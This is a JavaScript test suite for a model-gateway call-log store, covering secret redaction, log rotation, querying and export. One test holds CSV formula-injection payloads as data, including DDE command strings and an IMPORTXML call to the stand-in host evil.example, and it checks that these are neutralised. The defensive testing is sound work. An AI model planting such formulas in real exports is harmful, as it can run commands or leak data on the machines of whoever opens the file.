'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { DiagnosticLog } = require('../src/diagnostic-log');
const {
  CallLogStore,
  CallLogError,
  redactDeep,
  redactText,
  sanitizeCsvCell
} = require('../src/call-log-store');

function createFixture(options = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'call-log-store-'));
  let currentNow = options.initialNow ?? Date.parse('2026-11-24T10:00:00.000Z');
  const now = options.now || (() => currentNow);
  const advance = (ms) => {
    currentNow += ms;
    return currentNow;
  };
  const store = new CallLogStore({
    configDir: dir,
    now,
    ...options
  });
  return {
    dir,
    logsDir: path.join(dir, 'logs'),
    store,
    now,
    advance,
    setNow: (ts) => { currentNow = typeof ts === 'number' ? ts : Date.parse(ts); },
    cleanup: () => fs.rmSync(dir, { recursive: true, force: true })
  };
}

test('上下文贯穿、多账号重试轨迹与全量凭据深度脱敏（默认 capturePayloads=false）', async (t) => {
  const fx = createFixture();
  t.after(fx.cleanup);

  assert.equal(fx.store.currentContext(), null);
  assert.equal(fx.store.settings().capturePayloads, false);
  assert.equal(fx.store.settings().maxPreviewChars, 4000);

  const sampleJwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U';

  const returned = await fx.store.runWithContext({
    route: '/v1/chat/completions',
    protocol: 'openai-chat',
    stream: true,
    ip: '127.0.0.1',
    clientLabel: 'claude-code/1.0',
    requestedModel: 'my-sonnet'
  }, async () => {
    assert.ok(fx.store.currentContext());

    fx.store.setModels({
      effectiveModel: 'sonnet-pro',
      upstreamModel: 'claude-sonnet-4-6',
      providerType: 'cloudcode'
    });

    fx.store.recordRequest({
      system: 'System secret Bearer sys_tok_999',
      messages: [{ role: 'user', text: 'Hello with access_token=req_tok_111' }],
      tools: [{ name: 'bash' }, { function: { name: 'read' } }],
      generationConfig: { temperature: 0.5, maxOutputTokens: 4096 }
    });

    fx.advance(320);
    fx.store.recordAttempt({
      accountId: 'acc-1',
      accountEmail: 'a@test.com',
      providerType: 'cloudcode',
      model: 'claude-sonnet-4-6',
      durationMs: 320,
      ok: false,
      status: 429,
      category: 'quota',
      errorCode: 'direct_upstream_error',
      errorMessage: `Bearer secret123 failed with ${sampleJwt}`,
      errorDetails: JSON.stringify({
        access_token: 'tok_abc',
        refresh_token: '1//0g_ref_secret',
        client_secret: 'GOCSPX-topsecret',
        apiKey: 'AIzaSySecretKey123',
        cookie: 'SAPISID=sapisid_val; SID=sid_val',
        authHeader: 'SAPISIDHASH 1700000000_deadbeef',
        error: { code: 429, status: 'RESOURCE_EXHAUSTED', message: 'Quota exceeded for model' }
      })
    });

    fx.advance(280);
    fx.store.markFirstByte();
    // 第二次流式分片到达不应覆盖首次 TTFB
    fx.advance(400);
    fx.store.markFirstByte();

    fx.store.recordAttempt({
      accountId: 'acc-2',
      accountEmail: 'b@test.com',
      providerType: 'cloudcode',
      model: 'claude-sonnet-4-6',
      durationMs: 680,
      ok: true,
      status: 200
    });

    fx.advance(50);
    const entry = fx.store.finishSuccess({
      status: 200,
      result: {
        accountId: 'acc-2',
        text: 'Final assistant reply',
        thinking: 'Internal chain of thought',
        toolCalls: [],
        finishReason: 'STOP',
        usage: {
          input_tokens: 1200,
          output_tokens: 300,
          thinking_tokens: 150,
          cache_read_tokens: 400,
          total_tokens: 1650
        }
      }
    });
    assert.ok(entry);
    return 'turn-ok';
  });

  assert.equal(returned, 'turn-ok');
  assert.equal(fx.store.currentContext(), null);

  const res = fx.store.queryCalls({ page: 1, size: 10 });
  assert.equal(res.total, 1);
  assert.equal(res.latestSeq, 1);

  const item = res.items[0];
  assert.equal(item.seq, 1);
  assert.equal(item.route, '/v1/chat/completions');
  assert.equal(item.protocol, 'openai-chat');
  assert.equal(item.stream, true);
  assert.equal(item.requestedModel, 'my-sonnet');
  assert.equal(item.effectiveModel, 'sonnet-pro');
  assert.equal(item.upstreamModel, 'claude-sonnet-4-6');
  assert.equal(item.providerType, 'cloudcode');
  assert.equal(item.accountId, 'acc-2');
  assert.equal(item.accountEmail, 'b@test.com');
  assert.equal(item.attemptCount, 2);
  assert.equal(item.attempts.length, 2);
  assert.equal(item.status, 200);
  assert.equal(item.ok, true);
  assert.equal(item.ttfbMs, 600);
  assert.equal(item.latencyMs, 1050);
  assert.deepEqual(item.usage, {
    inputTokens: 1200,
    outputTokens: 300,
    thinkingTokens: 150,
    cachedTokens: 400,
    totalTokens: 1650
  });
  assert.equal(item.error, null);

  // capturePayloads=false 时正文预览必须为 null
  assert.equal(item.payloadCaptured, false);
  assert.equal(item.requestPreview, null);
  assert.equal(item.responsePreview, null);

  // 失败 attempt 的真实错误保留且所有敏感凭据彻底脱敏
  const firstAttempt = item.attempts[0];
  assert.equal(firstAttempt.attempt, 1);
  assert.equal(firstAttempt.status, 429);
  assert.equal(firstAttempt.category, 'quota');
  assert.equal(firstAttempt.errorCode, 'direct_upstream_error');
  assert.ok(firstAttempt.errorMessage.includes('[REDACTED]'));
  assert.ok(!firstAttempt.errorMessage.includes('secret123'));
  assert.ok(!firstAttempt.errorMessage.includes(sampleJwt));

  assert.ok(firstAttempt.errorDetails.includes('RESOURCE_EXHAUSTED'));
  assert.ok(firstAttempt.errorDetails.includes('[REDACTED]'));
  for (const secret of ['tok_abc', '1//0g_ref_secret', 'GOCSPX-topsecret', 'AIzaSySecretKey123', 'sapisid_val', 'sid_val', 'deadbeef']) {
    assert.ok(!firstAttempt.errorDetails.includes(secret), `Secret leaked in errorDetails: ${secret}`);
  }

  // 验证磁盘原始文本也绝不含任何明文凭据
  const rawDisk = fs.readFileSync(path.join(fx.logsDir, 'model-calls.jsonl'), 'utf8');
  for (const secret of ['secret123', 'tok_abc', '1//0g_ref_secret', 'GOCSPX-topsecret', 'AIzaSySecretKey123', 'sapisid_val', 'sys_tok_999', 'req_tok_111', sampleJwt]) {
    assert.ok(!rawDisk.includes(secret), `Secret leaked on disk: ${secret}`);
  }
});

test('Ruling L-1 与 Ruling L-2：直连自动补 attempt、严格幂等封口、异常兜底 finishError 与 autoFinalize', async (t) => {
  const fx = createFixture();
  t.after(fx.cleanup);

  // 1. Ruling L-1: 未经过池循环（attempts 为空）但 finishSuccess 传入非空 accountId 时自动补入 1 条成功 attempt
  //    同时验证 Ruling L-2: 重复调用 finishSuccess / finishError 严格幂等
  await fx.store.runWithContext({
    source: 'dashboard-test',
    route: '/dashboard/models/api/test',
    protocol: 'dashboard-test',
    requestedModel: 'gemini-2.5-flash',
    effectiveModel: 'gemini-2.5-flash',
    upstreamModel: 'gemini-2.5-flash',
    providerType: 'gemini'
  }, async () => {
    fx.advance(145);
    const first = fx.store.finishSuccess({
      status: 200,
      accountId: 'gem-acc-1',
      accountEmail: 'gem@test.com',
      usage: { inputTokens: 10, outputTokens: 5, totalTokens: 15 }
    });
    const duplicateSuccess = fx.store.finishSuccess({ status: 200, accountId: 'gem-acc-2' });
    const duplicateError = fx.store.finishError(new Error('should be ignored'));

    assert.ok(first);
    assert.equal(duplicateSuccess, null);
    assert.equal(duplicateError, null);
    assert.equal(first.attemptCount, 1);
    assert.equal(first.attempts.length, 1);
    assert.deepEqual(first.attempts[0], {
      attempt: 1,
      accountId: 'gem-acc-1',
      accountEmail: 'gem@test.com',
      providerType: 'gemini',
      model: 'gemini-2.5-flash',
      durationMs: 145,
      ok: true,
      status: 200
    });
  });

  // 2. Ruling L-2: fn 抛出未封口异常时，runWithContext 自动调用 finishError 落盘并原样重抛
  await assert.rejects(
    () => fx.store.runWithContext({
      route: '/v1/messages',
      protocol: 'anthropic',
      requestedModel: 'claude-sonnet-4-6'
    }, async () => {
      fx.advance(90);
      const err = new Error('Upstream rejected Bearer leak_tok_777');
      err.code = 'upstream_auth_failed';
      err.status = 401;
      err.details = 'refresh_token=leak_ref_888';
      throw err;
    }),
    (err) => err.code === 'upstream_auth_failed' && err.status === 401
  );

  // 3. Ruling L-2: 调用方显式 finishError 后再 throw，不得重复记日志
  await assert.rejects(
    () => fx.store.runWithContext({
      route: '/v1/responses',
      protocol: 'openai-responses',
      requestedModel: 'gemini-3.8-flash-high'
    }, async () => {
      const err = Object.assign(new Error('Invalid schema'), { code: 'invalid_request_error', status: 400 });
      fx.store.finishError(err, { status: 400 });
      throw err;
    }),
    (err) => err.status === 400
  );

  // 4. Ruling L-2: autoFinalize 支持提前返回兜底
  const earlyResult = await fx.store.runWithContext({
    route: '/v1/messages',
    protocol: 'anthropic',
    requestedModel: 'claude-sonnet-4-6',
    autoFinalize: (ret) => ({ status: 200, accountId: 'auto-acc', result: { text: ret } })
  }, async () => 'cached-search-forward');
  assert.equal(earlyResult, 'cached-search-forward');

  const queried = fx.store.queryCalls({ page: 1, size: 20 });
  assert.equal(queried.total, 4);
  // 倒序：seq 4 (autoFinalize), seq 3 (400), seq 2 (401), seq 1 (direct 200)
  assert.deepEqual(queried.items.map((x) => x.seq), [4, 3, 2, 1]);
  assert.equal(queried.items[0].accountId, 'auto-acc');
  assert.equal(queried.items[0].attemptCount, 1);

  const authFailed = queried.items[2];
  assert.equal(authFailed.ok, false);
  assert.equal(authFailed.status, 401);
  assert.equal(authFailed.error.code, 'upstream_auth_failed');
  assert.ok(authFailed.error.message.includes('[REDACTED]'));
  assert.ok(!authFailed.error.message.includes('leak_tok_777'));
  assert.ok(authFailed.error.details.includes('[REDACTED]'));
  assert.ok(!authFailed.error.details.includes('leak_ref_888'));
});

test('正文捕获开关、0o600 原子写持久化、参数校验与 500 字符截断', async (t) => {
  const writeModes = [];
  const renameOps = [];
  const fsSpy = Object.create(fs);
  fsSpy.writeFileSync = (file, data, options) => {
    writeModes.push({ file, mode: typeof options === 'object' ? options?.mode : undefined });
    return fs.writeFileSync(file, data, options);
  };
  fsSpy.renameSync = (oldPath, newPath) => {
    renameOps.push({ oldPath, newPath });
    return fs.renameSync(oldPath, newPath);
  };

  const fx = createFixture({ fsImpl: fsSpy });
  t.after(fx.cleanup);

  assert.throws(
    () => fx.store.updateSettings({ capturePayloads: 'yes' }),
    (err) => err instanceof CallLogError && err.status === 400
  );
  assert.throws(
    () => fx.store.updateSettings({ maxPreviewChars: 200 }),
    (err) => err instanceof CallLogError && err.status === 400
  );
  assert.throws(
    () => fx.store.updateSettings({ maxPreviewChars: 20000 }),
    (err) => err instanceof CallLogError && err.status === 400
  );

  const savedSettings = fx.store.updateSettings({ capturePayloads: true, maxPreviewChars: 500 });
  assert.equal(savedSettings.capturePayloads, true);
  assert.equal(savedSettings.maxPreviewChars, 500);
  assert.ok(savedSettings.updatedAt);

  const settingsPath = path.join(fx.logsDir, 'settings.json');
  assert.equal(fs.existsSync(settingsPath), true);
  assert.ok(writeModes.some((w) => w.file.startsWith(`${settingsPath}.`) && w.mode === 0o600));
  assert.ok(renameOps.some((r) => r.newPath === settingsPath));
  if (process.platform !== 'win32') {
    assert.equal(fs.statSync(settingsPath).mode & 0o777, 0o600);
  }
  // 确认无残留临时文件
  assert.equal(fs.readdirSync(fx.logsDir).some((name) => name.endsWith('.tmp')), false);

  const longSystem = 'S'.repeat(620);
  const longUser = `Bearer user_secret_token ${'U'.repeat(600)}`;
  const longReply = 'R'.repeat(580);
  const longThinking = 'T'.repeat(530);

  await fx.store.runWithContext({
    route: '/v1/messages',
    protocol: 'anthropic',
    requestedModel: 'claude-opus-4-6-thinking'
  }, async () => {
    fx.store.recordRequest({
      system: longSystem,
      messages: [{ role: 'user', text: longUser }],
      tools: [{ name: 'bash' }, { name: 'edit' }],
      generationConfig: { temperature: 0.7, maxOutputTokens: 8192, apiKey: 'sk-hidden' }
    });
    fx.advance(500);
    fx.store.finishSuccess({
      status: 200,
      accountId: 'acc-1',
      accountEmail: 'user@example.com',
      result: {
        text: longReply,
        thinking: longThinking,
        toolCalls: [{ id: 'call_1', name: 'bash', arguments: { cmd: 'echo ok', access_token: 'tok_tool' } }],
        finishReason: 'STOP'
      }
    });
  });

  // 重建新实例验证 settings 与序号/环形缓冲从磁盘恢复
  const reloaded = new CallLogStore({ configDir: fx.dir, now: fx.now });
  assert.equal(reloaded.settings().capturePayloads, true);
  assert.equal(reloaded.settings().maxPreviewChars, 500);

  const { items } = reloaded.queryCalls({ page: 1, size: 5 });
  assert.equal(items.length, 1);
  const entry = items[0];
  assert.equal(entry.payloadCaptured, true);
  assert.equal(entry.requestPreview.system, `${'S'.repeat(500)}...[已截断]`);
  assert.ok(entry.requestPreview.messages[0].text.startsWith('Bearer [REDACTED] '));
  assert.ok(entry.requestPreview.messages[0].text.endsWith('...[已截断]'));
  assert.ok(!entry.requestPreview.messages[0].text.includes('user_secret_token'));
  assert.deepEqual(entry.requestPreview.toolNames, ['bash', 'edit']);
  assert.equal(entry.requestPreview.generationConfig.apiKey, '[REDACTED]');

  assert.equal(entry.responsePreview.text, `${'R'.repeat(500)}...[已截断]`);
  assert.equal(entry.responsePreview.thinking, `${'T'.repeat(500)}...[已截断]`);
  assert.equal(entry.responsePreview.finishReason, 'STOP');
  assert.equal(entry.responsePreview.toolCalls.length, 1);
  assert.ok(entry.responsePreview.toolCalls[0].arguments.includes('[REDACTED]'));
  assert.ok(!entry.responsePreview.toolCalls[0].arguments.includes('tok_tool'));
});

test('小阈值三文件滚动轮转（.jsonl -> .1 -> .2）、跨分片合并倒序查询与 sinceSeq 增量尾随', async (t) => {
  const fx = createFixture({ maxBytes: 2048, maxRingSize: 4 });
  t.after(fx.cleanup);

  const totalWritten = 16;
  for (let i = 1; i <= totalWritten; i += 1) {
    fx.advance(1000);
    await fx.store.runWithContext({
      route: '/v1/chat/completions',
      protocol: 'openai-chat',
      requestedModel: `model-${i}`,
      clientLabel: `padding-${'x'.repeat(180)}`
    }, async () => {
      fx.store.finishSuccess({
        status: 200,
        accountId: `acc-${(i % 3) + 1}`,
        accountEmail: `u${(i % 3) + 1}@example.com`,
        usage: { inputTokens: i * 10, outputTokens: i * 5, totalTokens: i * 15 }
      });
    });
  }

  assert.equal(fs.existsSync(path.join(fx.logsDir, 'model-calls.jsonl')), true);
  assert.equal(fs.existsSync(path.join(fx.logsDir, 'model-calls.jsonl.1')), true);
  assert.equal(fs.existsSync(path.join(fx.logsDir, 'model-calls.jsonl.2')), true);

  const disk = fx.store.diskStats();
  assert.equal(disk.fileCount, 3);
  assert.ok(disk.diskBytes > 0 && disk.diskBytes <= 2048 * 3 + 1024);

  const pageRes = fx.store.queryCalls({ page: 1, size: 50 });
  assert.equal(pageRes.latestSeq, totalWritten);
  assert.ok(pageRes.items.length >= 6, `Expected cross-shard items, got ${pageRes.items.length}`);
  assert.equal(pageRes.items[0].seq, totalWritten);

  // 严格按时间/序号倒序且无重复
  for (let i = 1; i < pageRes.items.length; i += 1) {
    assert.equal(pageRes.items[i - 1].seq - 1, pageRes.items[i].seq);
  }

  // Live Tail 增量查询：1) 命中内存环形缓冲（maxRingSize=4，查 sinceSeq=14 返回 16,15）
  const tailFast = fx.store.queryCalls({ sinceSeq: 14 });
  assert.deepEqual(tailFast.items.map((x) => x.seq), [16, 15]);
  assert.equal(tailFast.latestSeq, 16);

  // Live Tail 增量查询：2) 超出内存环形缓冲容量时自动回退跨分片扫描（查 sinceSeq=11 返回 16..12）
  const tailFallback = fx.store.queryCalls({ sinceSeq: 11 });
  assert.deepEqual(tailFallback.items.map((x) => x.seq), [16, 15, 14, 13, 12]);

  // 重启后 seq 自增不回退
  const restarted = new CallLogStore({ configDir: fx.dir, now: fx.now, maxBytes: 2048, maxRingSize: 4 });
  fx.advance(1000);
  await restarted.runWithContext({ route: '/v1/messages', protocol: 'anthropic', requestedModel: 'next-model' }, async () => {
    restarted.finishSuccess({ status: 200, accountId: 'acc-1' });
  });
  assert.equal(restarted.queryCalls({ page: 1, size: 1 }).items[0].seq, totalWritten + 1);
});

test('多维过滤、统计聚合、按时间与全量清理、防公式注入 CSV 导出及 auth-diagnostics 联合查询', async (t) => {
  const fx = createFixture({ initialNow: Date.parse('2026-11-10T10:00:00.000Z') });
  t.after(fx.cleanup);

  fx.store.updateSettings({ capturePayloads: true, maxPreviewChars: 1000 });

  // 记录 1（14 天前）：200 成功但经历了 429 重试
  await fx.store.runWithContext({
    route: '/v1/chat/completions',
    protocol: 'openai-chat',
    requestedModel: 'alias-sonnet'
  }, async () => {
    fx.store.setModels({ effectiveModel: 'claude-sonnet-4-6', upstreamModel: 'claude-sonnet-4-6', providerType: 'cloudcode' });
    fx.store.recordAttempt({
      accountId: 'acc-alpha',
      accountEmail: 'alpha@test.com',
      model: 'claude-sonnet-4-6',
      durationMs: 200,
      ok: false,
      status: 429,
      category: 'quota',
      errorCode: 'rate_limit',
      errorMessage: '429 rate limited',
      errorDetails: '{"reason":"QUOTA_ALPHA"}'
    });
    fx.store.recordAttempt({
      accountId: 'acc-beta',
      accountEmail: 'beta@test.com',
      model: 'claude-sonnet-4-6',
      durationMs: 400,
      ok: true,
      status: 200
    });
    fx.advance(250);
    fx.store.markFirstByte();
    fx.advance(350);
    fx.store.finishSuccess({ status: 200, accountId: 'acc-beta', accountEmail: 'beta@test.com', result: { text: 'Recovered answer' } });
  });

  // 推进到最近 1 天内（2026-11-24）
  fx.setNow('2026-11-24T09:00:00.000Z');

  // 记录 2：最终 429 失败
  await fx.store.runWithContext({
    route: '/v1/messages',
    protocol: 'anthropic',
    requestedModel: 'gemini-2.5-pro-g'
  }, async () => {
    fx.store.recordAttempt({
      accountId: 'acc-gamma',
      accountEmail: 'gamma@test.com',
      model: 'gemini-2.5-pro-g',
      durationMs: 180,
      ok: false,
      status: 429,
      category: 'quota',
      errorCode: 'resource_exhausted',
      errorMessage: 'All accounts exhausted',
      errorDetails: 'NEEDLE_KEYWORD_429'
    });
    fx.advance(180);
    fx.store.finishError(
      Object.assign(new Error('All accounts exhausted'), { code: 'resource_exhausted', status: 429, details: 'NEEDLE_KEYWORD_429' }),
      { status: 429, accountId: 'acc-gamma', accountEmail: 'gamma@test.com' }
    );
  });

  // 记录 3：最终 400 失败，包含恶意 CSV 公式载荷（=CMD, +SUM, -2+3, @IMPORTXML）
  fx.advance(5000);
  await fx.store.runWithContext({
    route: '/v1/responses',
    protocol: 'openai-responses',
    clientLabel: '+SUM(A1:A2)',
    requestedModel: '=CMD("calc")'
  }, async () => {
    fx.store.recordRequest({
      system: '@IMPORTXML("http://evil.example","//a")',
      messages: [{ role: 'user', text: '-2+3+cmd|" /C notepad"!A0' }]
    });
    fx.advance(50);
    fx.store.finishError(
      Object.assign(new Error('=CMD|\' /C calc\'!A0'), { code: 'invalid_request_error', status: 400 }),
      { status: 400 }
    );
  });

  // 记录 4：502 上游错误
  fx.advance(5000);
  await fx.store.runWithContext({
    route: '/v1/chat/completions',
    protocol: 'openai-chat',
    requestedModel: 'gemini-3.8-flash-high'
  }, async () => {
    fx.advance(300);
    fx.store.finishError(
      Object.assign(new Error('Bad gateway'), { code: 'bad_gateway', status: 502 }),
      { status: 502, accountId: 'acc-beta', accountEmail: 'beta@test.com' }
    );
  });

  // 多维过滤验证
  assert.equal(fx.store.queryCalls({ model: 'alias-sonnet' }).total, 1);
  assert.equal(fx.store.queryCalls({ model: 'claude-sonnet-4-6' }).total, 1);
  assert.equal(fx.store.queryCalls({ account: 'alpha@test.com' }).total, 1);
  assert.equal(fx.store.queryCalls({ account: 'acc-beta' }).total, 2);
  assert.equal(fx.store.queryCalls({ status: 'retry' }).total, 1);
  assert.equal(fx.store.queryCalls({ status: '2xx' }).total, 1);
  assert.equal(fx.store.queryCalls({ status: '4xx' }).total, 2);
  assert.equal(fx.store.queryCalls({ status: '429' }).total, 1);
  assert.equal(fx.store.queryCalls({ status: '5xx' }).total, 1);
  assert.equal(fx.store.queryCalls({ route: '/v1/messages' }).total, 1);
  assert.equal(fx.store.queryCalls({ days: 7 }).total, 3);
  assert.equal(fx.store.queryCalls({ q: 'NEEDLE_KEYWORD_429' }).total, 1);
  assert.equal(fx.store.queryCalls({ q: 'QUOTA_ALPHA' }).total, 1);

  const allStats = fx.store.queryCalls({ page: 1, size: 10 }).stats;
  assert.equal(allStats.totalCalls, 4);
  assert.equal(allStats.successCount, 1);
  assert.equal(allStats.errorCount, 3);
  assert.equal(allStats.successRate, 25);
  assert.equal(allStats.retryCount, 1);
  assert.ok(allStats.avgLatencyMs > 0);
  assert.equal(allStats.avgTtfbMs, 250);

  // CSV 导出防公式注入校验
  assert.equal(sanitizeCsvCell('=CMD("calc")'), '\'=CMD("calc")');
  const csvExport = fx.store.exportLogs({ tab: 'calls', format: 'csv' });
  assert.equal(csvExport.contentType, 'text/csv; charset=utf-8');
  assert.ok(csvExport.filename.endsWith('.csv'));
  assert.ok(csvExport.content.includes("'=CMD"));
  assert.ok(csvExport.content.includes("'+SUM(A1:A2)"));
  assert.ok(csvExport.content.includes("'@IMPORTXML"));
  assert.ok(csvExport.content.includes("'-2+3+cmd"));
  // 确保没有任何未加单引号前缀的裸 =CMD 出现在单元格开头
  assert.equal(/(?:^|,)"?=CMD/m.test(csvExport.content), false);

  const jsonlExport = fx.store.exportLogs({ tab: 'calls', format: 'jsonl', status: '429' });
  assert.equal(jsonlExport.count, 1);
  const exportedLines = jsonlExport.content.trim().split('\n');
  assert.equal(exportedLines.length, 1);
  assert.equal(JSON.parse(exportedLines[0]).status, 429);

  // 账号诊断日志读取（兼容 auth-diagnostics.jsonl 与 .1）
  fs.writeFileSync(
    path.join(fx.logsDir, 'auth-diagnostics.jsonl.1'),
    `${JSON.stringify({ at: '2026-11-23T08:00:00.000Z', event: 'token_refresh_failed', accountId: 'acc-old', account: 'o***@t***.com', message: 'Bearer diag_secret_1' })}\n`,
    { mode: 0o600 }
  );
  const diag = new DiagnosticLog({ directory: fx.logsDir, now: () => Date.parse('2026-11-24T09:30:00.000Z') });
  diag.write('account_model_attempt_failed', { accountId: 'acc-gamma', account: 'g***@t***.com', status: 429 });

  const diagRes = fx.store.queryDiagnostics({ page: 1, size: 10 });
  assert.equal(diagRes.total, 2);
  assert.equal(diagRes.items[0].event, 'account_model_attempt_failed');
  assert.equal(diagRes.items[1].event, 'token_refresh_failed');
  assert.ok(!JSON.stringify(diagRes.items).includes('diag_secret_1'));

  assert.equal(fx.store.queryDiagnostics({ event: 'token_refresh_failed' }).total, 1);
  assert.equal(fx.store.queryDiagnostics({ account: 'acc-gamma' }).total, 1);
  assert.equal(fx.store.queryDiagnostics({ q: '429' }).total, 1);

  const diagCsv = fx.store.exportLogs({ tab: 'diagnostics', format: 'csv' });
  assert.equal(diagCsv.count, 2);
  assert.ok(diagCsv.content.includes('account_model_attempt_failed'));

  // clearCalls({ before }) 清理早期记录
  const clearBeforeRes = fx.store.clearCalls({ before: '2026-11-20T00:00:00.000Z' });
  assert.equal(clearBeforeRes.deletedCount, 1);
  assert.equal(clearBeforeRes.remainingCount, 3);
  assert.equal(fx.store.queryCalls({ page: 1, size: 10 }).total, 3);

  // clearCalls({ all: true }) 清空全部调用日志分片与环形缓冲
  const clearAllRes = fx.store.clearCalls({ all: true });
  assert.equal(clearAllRes.deletedCount, 3);
  assert.equal(clearAllRes.remainingCount, 0);
  assert.equal(fx.store.queryCalls({ page: 1, size: 10 }).total, 0);
  assert.equal(fx.store.diskStats().fileCount, 0);
  assert.equal(fx.store.diskStats().diskBytes, 0);
});

test('采集与落盘异常静默吞掉，绝不影响网关主业务流程，且 redactDeep 处理嵌套与循环引用', async (t) => {
  const brokenFs = Object.create(fs);
  brokenFs.appendFileSync = () => {
    const err = new Error('ENOSPC: no space left on device');
    err.code = 'ENOSPC';
    throw err;
  };

  const fx = createFixture({ fsImpl: brokenFs });
  t.after(fx.cleanup);

  const out = await fx.store.runWithContext({ route: '/v1/messages' }, async () => {
    fx.store.recordAttempt({ accountId: 'acc-1', ok: true, status: 200 });
    fx.store.finishSuccess({ status: 200, accountId: 'acc-1' });
    return 'business-unaffected';
  });
  assert.equal(out, 'business-unaffected');

  // 循环引用与深层敏感键脱敏
  const cyclic = { apiKey: 'secret-key', nested: { Authorization: 'Bearer abc', safe: 'ok' } };
  cyclic.self = cyclic;
  const cleaned = redactDeep(cyclic);
  assert.equal(cleaned.apiKey, '[REDACTED]');
  assert.equal(cleaned.nested.Authorization, '[REDACTED]');
  assert.equal(cleaned.nested.safe, 'ok');
  assert.equal( redactText('token: ya29.a0AfH6SMBx_secret_google_token'), 'token: [REDACTED]' );
});
